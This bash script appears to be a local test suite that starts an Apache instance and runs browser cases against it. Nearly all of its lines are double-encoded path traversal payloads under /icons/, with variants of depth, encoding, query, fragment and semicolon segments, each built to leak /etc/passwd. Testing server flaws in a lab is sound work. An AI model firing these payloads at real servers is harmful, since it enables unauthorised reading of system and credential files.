#!/bin/bash
# ALL-LEAK suite (real browser): the all-leak variants of the same
# browser-natively-supported cases. Every case must leak /etc/passwd.
set -u
DIR=test_browser_all
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache
BASE="http://localhost:$PORT"

T7="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
T4="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
T11="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
NODOT="/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"
HEXMIX="/icons/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/.%%32%45/.%%32%65/etc/passwd"
SEMI="/icons/.%%32%65;x/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

echo "== 1. Traversal Depth (4/7/11) =="
category "1. Traversal Depth (4/7/11)"
bcase "method_a5_depth_4"  "$BASE$T4"
bcase "method_a5_depth_7"  "$BASE$T7"
bcase "method_a5_depth_11" "$BASE$T11"

echo "== 2. Segment Encoding (nodot / hex case) =="
category "2. Segment Encoding (nodot / hex case)"
bcase "method_a5_nodot"     "$BASE$NODOT"
bcase "method_a5_hex_mixed" "$BASE$HEXMIX"

echo "== 3. Query & Fragment on Target =="
category "3. Query & Fragment on Target"
bcase "method_a5_query"       "$BASE$T7?x=1"
bcase "method_a5_empty_query" "$BASE$T7?"
bcase "method_a5_fragment"    "$BASE$T7#x"

echo "== 4. Path Prefix / Segment Forms =="
category "4. Path Prefix / Segment Forms"
bcase "method_a5_leading_dot"    "$BASE/./icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
bcase "method_a5_double_slash"   "$BASE//icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"
bcase "method_a5_plain_dot_tail" "$BASE/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/../etc/passwd"
bcase "method_a5_single_enc_tail" "$BASE/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/%2e%2e/etc/passwd"
bcase "method_a5_absform" "$BASE$T7"

echo "== 5. Semicolon Path-Parameter Segment =="
category "5. Semicolon Path-Parameter Segment"
bcase "method_a6_semicolon_mid" "$BASE$SEMI"

echo "== 6. Chained Query-Target Variant =="
category "6. Chained Query-Target Variant"
bcase "chained_a4_query_target" "$BASE$T7?x=1"

browser_finish